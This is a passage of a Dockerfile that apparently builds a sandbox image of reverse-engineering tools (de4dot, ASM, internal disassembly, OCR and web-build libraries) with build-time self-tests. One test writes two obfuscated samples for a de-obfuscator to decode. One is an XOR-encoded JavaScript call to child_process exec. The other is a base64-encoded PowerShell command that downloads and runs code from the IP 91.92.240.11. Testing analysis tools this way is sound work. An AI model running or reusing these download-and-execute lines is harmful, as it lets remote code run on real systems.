    && /opt/retools/bin/uncompyle6 --version && /opt/retools/bin/xlmdeobfuscator --help >/dev/null
RUN git clone -q https://github.com/de4dot/de4dot.git /tmp/de4dot && cd /tmp/de4dot \
    && git checkout -q b7d5728fc0c82fb0ad758e3a4c0fbb70368a4853 \
    && mkdir -p /tmp/dehome && HOME=/tmp/dehome DOTNET_CLI_TELEMETRY_OPTOUT=1 /opt/dotnet/dotnet publish de4dot/de4dot.csproj -c Release -f netcoreapp3.1 -o /opt/de4dot \
         -p:TargetFrameworks=netcoreapp3.1 -p:LangVersion=8.0 -p:TreatWarningsAsErrors=false -nowarn:NU1903,NU1902,NETSDK1138 -v q \
    && rm -rf /tmp/de4dot /tmp/dehome /tmp/NuGetScratch* /opt/de4dot/*.pdb \
    && DOTNET_ROLL_FORWARD=LatestMajor HOME=/tmp /opt/dotnet/dotnet /opt/de4dot/de4dot.dll --help | head -3
RUN mkdir -p /opt/msre-java && cd /opt/msre-java \
    && curl -fsSL -o asm.jar https://repo1.maven.org/maven2/org/ow2/asm/asm/9.7.1/asm-9.7.1.jar \
    && echo "8cadd43ac5eb6d09de05faecca38b917a040bb9139c7edeb4cc81c740b713281  asm.jar" | sha256sum -c -

# msre: the library behind disassemble / decompile / binary_info /
# extract_strings / hex_dump / unpack_binary / gdb_batch (the skills in
# webapp/default-skills.json are thin wrappers over it), and mscompile, the one
# behind compile_code; msweb, behind build_web_app and code_libraries. Last
# layers, so a change rebuilds the image in seconds.
COPY mscompile /usr/local/lib/python3.12/site-packages/mscompile
COPY msre /usr/local/lib/python3.12/site-packages/msre
COPY msweb/__init__.py msweb/build.mjs msweb/next.mjs msweb/serve.py msweb/catalog.txt msweb/check.py /usr/local/lib/python3.12/site-packages/msweb/
COPY msweb/recipes /usr/local/lib/python3.12/site-packages/msweb/recipes
COPY msweb/next /usr/local/lib/python3.12/site-packages/msweb/next
COPY msocr /usr/local/lib/python3.12/site-packages/msocr
RUN python3 /usr/local/lib/python3.12/site-packages/msweb/check.py
# A real reading, so a missing model or library fails the build here.
RUN python3 -c "from PIL import Image, ImageDraw, ImageFont; import glob, msocr; f=ImageFont.truetype(glob.glob('/usr/share/fonts/truetype/**/DejaVuSans.ttf', recursive=True)[0], 40); im=Image.new('RGB',(900,200),'white'); ImageDraw.Draw(im).text((40,70),'Invoice 4521 is due on Friday',font=f,fill='black'); im.save('/tmp/ocrcheck.png'); r=msocr.read_image('/tmp/ocrcheck.png'); print('msocr', msocr.VERSION, r); assert r['engine']=='ppocr' and 'Invoice 4521' in r['text']" && rm -f /tmp/ocrcheck.png
RUN python3 -c "import msre; from msre import core, gosym, native, managed, info, strings, unpack, gdb, script, triage, flare; print('msre', msre.VERSION); import mscompile; print('mscompile', mscompile.VERSION)"
# The Java string-decryption harness (source travels with msre).
RUN cd /opt/msre-java && javac -nowarn -cp asm.jar -d . /usr/local/lib/python3.12/site-packages/msre/java/StringHarness.java 2>/dev/null; ls /opt/msre-java/StringHarness.class
# The script de-obfuscator really decodes: a string table behind a decoder
# function (JavaScript, run in an empty interpreter) and a PowerShell layer.
RUN mkdir -p /tmp/dq && cd /tmp/dq \
    && printf '%s\n' 'function d(i){var t=[[105,118,119,116,118,60,40,39,113,36,110,122,100,98,33,100,126,98,60,115],[98,106,106,104,97,89,119,122,102,105,110,127,126]];var s="";for(var j=0;j<t[i].length;j++)s+=String.fromCharCode(t[i][j]^(j+1));return s}' 'var u=d(0);var m=require(d(1));m.exec(d(0));console.log(d(0),d(1),d(0),d(1));' > a.js \
    && printf '%s\n' 'powershell -nop -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AOQAxAC4AOQAyAC4AMgA0ADAALgAxADEALwBhACcAKQA=' > b.bat \
    && python3 -c "from msre import script; a=script.deobfuscate('/tmp/dq/a.js', out_dir='/tmp/dq/o'); b=script.deobfuscate('/tmp/dq/b.bat', out_dir='/tmp/dq/o'); print(a.get('stringDecoders'), a['_strings'][:3], b['_strings'][:1]); assert a.get('stringDecoders') and 'child_process' in a['_strings'] and '91.92.240.11' in b['_text']" \
    && rm -rf /tmp/dq

USER sandbox
WORKDIR /tmp

CMD ["python3", "--version"]
